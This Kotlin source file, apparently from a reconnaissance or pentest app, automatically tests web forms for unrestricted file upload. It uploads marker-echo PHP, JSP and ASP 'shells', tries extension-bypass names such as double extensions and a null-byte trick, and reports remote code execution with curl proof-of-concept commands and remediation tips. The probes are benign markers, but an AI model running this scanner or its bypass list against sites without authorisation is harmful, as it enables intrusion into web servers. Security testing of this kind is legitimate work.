package com.hackrecon.app

import okhttp3.MultipartBody
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody

object UploadCheck {
    private data class Shell(val filename: String, val body: String, val marker: String)
    private fun marker(): String = "ARK" + System.nanoTime().toString().takeLast(8)

    private fun shells(m: String) = listOf(
        Shell("ark.php", "<?php echo '$m'; ?>", m),
        Shell("ark.phtml", "<?php echo '$m'; ?>", m),
        Shell("ark.php5", "<?php echo '$m'; ?>", m),
        Shell("ark.jsp", "<% out.print(\"$m\"); %>", m),
        Shell("ark.asp", "<% Response.Write(\"$m\") %>", m),
        Shell("ark.aspx", "<%@ Page Language=\"C#\" %><% Response.Write(\"$m\"); %>", m)
    )

    private fun bypassNames() = listOf("ark.php.jpg", "ark.PhP", "ark.PHP5", "ark.php%00.jpg", "ark.phtml.jpg", "ark.php5.jpg")

    fun run(base: String, forms: List<Form>): List<Finding> {
        val out = ArrayList<Finding>()
        for (form in forms.filter { it.fileFields.isNotEmpty() }) {
            val m = marker()
            for (sh in shells(m)) tryUpload(base, form, sh)?.let { out.add(it) }
            for (b in bypassNames()) tryUpload(base, form, Shell(b, "<?php echo '$m'; ?>", m))?.let { out.add(it) }
        }
        return out
    }

    private fun tryUpload(base: String, form: Form, sh: Shell): Finding? {
        val mp = MultipartBody.Builder().setType(MultipartBody.FORM)
        for (p in form.params) mp.addFormDataPart(p, "1")
        for (ff in form.fileFields) mp.addFormDataPart(ff, sh.filename, sh.body.toRequestBody("application/octet-stream".toMediaType()))
        val r = runCatching {
            Http.client.newCall(Request.Builder().url(form.action).post(mp.build())
                .header("User-Agent", "Mozilla/5.0").build()).execute().use { resp ->
                Resp(resp.code, resp.body?.string() ?: "", emptyMap(), form.action, 0)
            }
        }.getOrNull() ?: return null

        if (r.body.contains(sh.marker) && !r.body.contains("<?php")) return Finding(
            "Shell upload — RCE (${sh.filename})", Severity.CRITICAL,
            "Uploaded ${sh.filename} executed.", "endpoint: ${form.action}\n${r.body.take(400)}",
            form.action, exploitable = true, exploitKind = "exposure", exploitTarget = form.action,
            poc = "curl -F '${form.fileFields.first()}=@${sh.filename}' ${form.action}",
            remediation = "Whitelist extensions; store outside webroot; disable execution."
        )
        if (r.body.contains("<?php") || r.body.contains("<%")) return Finding(
            "Unrestricted file upload (${sh.filename})", Severity.HIGH,
            "Server accepted ${sh.filename} but did not execute.", "endpoint: ${form.action}",
            form.action, remediation = "Whitelist extensions; store outside webroot."
        )
        val found = Regex("""(https?://[^\s"'<>]+|/[A-Za-z0-9_\-/]+\.(php|phtml|jsp|asp|aspx|php5))""").find(r.body)?.value ?: return null
        val fetchUrl = if (found.startsWith("http")) found else base.trimEnd('/') + found
        val r2 = runCatching { Http.get(fetchUrl) }.getOrNull() ?: return null
        if (r2.body.contains(sh.marker) && !r2.body.contains("<?php")) return Finding(
            "Shell upload — RCE (${sh.filename})", Severity.CRITICAL,
            "Uploaded shell executing at $fetchUrl.", r2.body.take(400), fetchUrl,
            exploitable = true, exploitKind = "exposure", exploitTarget = fetchUrl,
            poc = "curl -F '${form.fileFields.first()}=@${sh.filename}' ${form.action}\ncurl $fetchUrl",
            remediation = "Whitelist extensions; disable execution in upload dir."
        )
        return null
    }
}
